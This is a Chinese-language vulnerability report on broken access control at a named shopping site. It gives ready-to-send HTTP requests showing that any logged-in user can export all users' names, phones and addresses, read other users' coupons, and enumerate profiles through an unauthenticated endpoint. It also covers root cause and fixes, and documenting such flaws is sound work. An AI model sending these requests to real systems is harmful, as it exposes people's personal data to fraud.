# nanac /userAddress/all 水平越权：任意普通登录用户导出全量他人收货地址 PII

## 结论

后端 list 接口处于全局鉴权过滤器内（无 token → 401），但**只校验登录、不校验角色与数据归属**：
`Authorization` 里的 accessToken（普通用户，admin=false）对应的 userId 被完全忽略，
接口直接按请求体里的分页参数返回 `user_address` 全表。

关键判据：**query 里不传 userId 就是全量，传入 userId 过滤恢复正常** —— 说明过滤条件本身工作，
缺的是「把会话 userId 强制注入查询」这一步。

## 复现（响应已脱敏，真实姓名/手机/门牌不入库）

### 1) 命中：缺 userId → 一页取全表

```
POST /userAddress/all HTTP/1.1
Host: nanac.memenana.com
Authorization: Bearer <REDACTED>
Content-Type: application/json

{"query":{},"size":99}
```

```
HTTP 200
{
  "content": [
    {"id":"<addr-id>","userId":"<uid-A>","provinceName":"江苏省","cityName":"连云港市",
     "districtName":"海州区","address":"<详细门牌已脱敏>","name":"滕*","phone":"186****2186","def":true},
    ... 共 41 条
  ],
  "totalElements": 41
}
```

判据三点同时成立：
- `content[].userId` 出现 **23 个不同 uid**，均非当前会话用户；
- `totalElements=41` 远大于本人地址条数 → 可翻页取全表；
- 字段=姓名 + 手机号 + 省市区 + 详细住址，直接可用 PII。

### 2) 加 del:false 仍是全量（只是少掉逻辑删除行）

```
{"query":{"del":false},"size":99}   → 200, totalElements=26（18 个不同 userId）
```
说明 del 生效而 userId 条件缺省即全量，不是参数被整体忽略。

### 3) 阳性对照：传 userId 过滤生效（排除「接口忽略 query」误判）

```
{"query":{"userId":"<自己的uid>","del":false},"size":99}
→ 200, totalElements=2，content 全部为该 uid
```

### 4) 阴性对照：去掉 token 即 401（证明鉴权存在，缺的是授权）

```
POST /userAddress/all
Content-Type: application/json

{"query":{},"size":99}
```
```
HTTP 401            (845 字节统一 401 页：<img src="../static/401.png">)
```

### 5) 记录级越权：拿 id 直接读他人地址

```
GET /userAddress/get/<addr-id> HTTP/1.1
Host: nanac.memenana.com
Authorization: Bearer <REDACTED>
→ 200 {"id":"<addr-id>","userId":"<uid-A>","name":"滕*","phone":"186****2186",...}
```
同一 URL 去掉 token → 401。列表 + 按 id 两个入口同源，均只校验登录。

### 6) 交叉对账（证明数据与账号真实绑定）

```
GET /user/get/<uid-A>   （参考：该端点本身零鉴权）
→ 200 {"id":"<uid-A>","nickname":"*","email":"186****2186@163.com"}
```
email 本地部分与地址记录 phone 一致，说明导出的不是脏数据/测试数据。

### 7) 同病接口：/userCoupon/all

```
POST /userCoupon/all  {"page":1,"size":2,"query":{}}
→ 200 {"content":[{"id":"...","userId":"<uid-B>","couponId":"1",...}]}
```
同一 token 返回他人 userId 的优惠券 → 是「全项目 list 接口未按当前用户过滤」的系统性问题。

### 8) /user/get/{id} 完全免鉴权（独立面）

```
GET /user/get/<uid-B>          （无 Authorization / Cookie）
→ 200 {"id":"<uid-B>","username":"...","email":"***@qq.com","admin":false,...}
```
不存在 id → `500 {"code":1009,"error":"No records found."}`，可按递增 uid 批量读取用户资料。

## 根因

- 全局鉴权过滤器只做 `token 有效 → 放行`，未把 token 解析出的 userId 注入查询条件；
- Controller/Service 的 PageQuery 直接透传给 JPA/Mapper 的 `findAll(query)` 全表分页查询；
- 缺少 `@PreAuthorize("hasRole('ADMIN')")` 之类角色注解，也缺少 `where userId = currentUser` 的归属过滤。

## 影响

普通注册用户即可分页导出全站用户真实姓名、手机号、详细收货地址（社工、精准诈骗、短信面复用）
及优惠券资产视图；`/user/get/{id}` 零鉴权再叠加邮箱与账号画像。无需管理员、无需任何绕过链，单 token 即可。

## 修复建议

1. list 接口在 Service 层强制注入 `currentUserId`，忽略请求体里任何用户维度字段；
2. 需要全量视图的接口单独建管理端路由并加角色注解；
3. `/userAddress/get/{id}`、`/user/get/{id}` 加鉴权并做「本人 or 管理员」归属判断；
4. 统一 401/403 语义：未登录 401、无权 403，本次全部落成 401 页说明未区分。